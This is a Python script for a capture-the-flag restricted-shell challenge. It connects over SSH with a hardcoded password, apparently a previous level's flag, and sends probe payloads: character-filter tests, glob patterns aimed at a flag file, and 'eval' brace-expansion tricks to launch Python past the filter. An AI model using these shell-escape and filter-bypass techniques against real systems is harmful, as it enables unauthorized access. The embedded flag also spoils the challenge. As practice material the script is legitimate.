#!/usr/bin/env python3
import sys
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10253
USER = "level6"
PASSWORD = "FLAG-PcttpB5gR3faGUnuf6i1VP90ZMj42IEn"


def read_until(chan, timeout=4.0):
    end = time.time() + timeout
    data = []
    while time.time() < end:
        while chan.recv_ready():
            data.append(chan.recv(8192).decode("utf-8", "replace"))
            text = "".join(data)
            if "Your input:" in text:
                return text
        time.sleep(0.05)
    return "".join(data)


def probe(payload):
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST, port=PORT, username=USER, password=PASSWORD, look_for_keys=False, allow_agent=False, timeout=10)
    chan = client.invoke_shell(term="vt100", width=200, height=80)
    read_until(chan, 5.0)
    chan.sendall(payload + "\n")
    out = read_until(chan, 4.0)
    chan.close()
    client.close()
    return "Exit status: 0" in out, "Exit status: 1" in out, "Restricted characters" in out, out


def main():
    payloads = sys.argv[1:] or [
        ":?",
        ":[",
        ":]",
        ":<",
        ":$",
        ":-",
        ":*",
        ":.",
        ":/",
        ":{",
        ":}",
        "a=/???/??????/????????",
        "a=/home/level6/flag.txt",
        "eval eval py{o..u}hon",
        "eval eval py{o..u}hon\\\\ -c\\\\ 0",
        "eval echo hi",
    ]
    for payload in payloads:
        ok, one, blocked, out = probe(payload)
        print(f"PAYLOAD={payload!r} OK0={ok} OK1={one} BLOCKED={blocked}")
        print(out.replace("\r", "").replace("\n", "|")[:700])


if __name__ == "__main__":
    main()
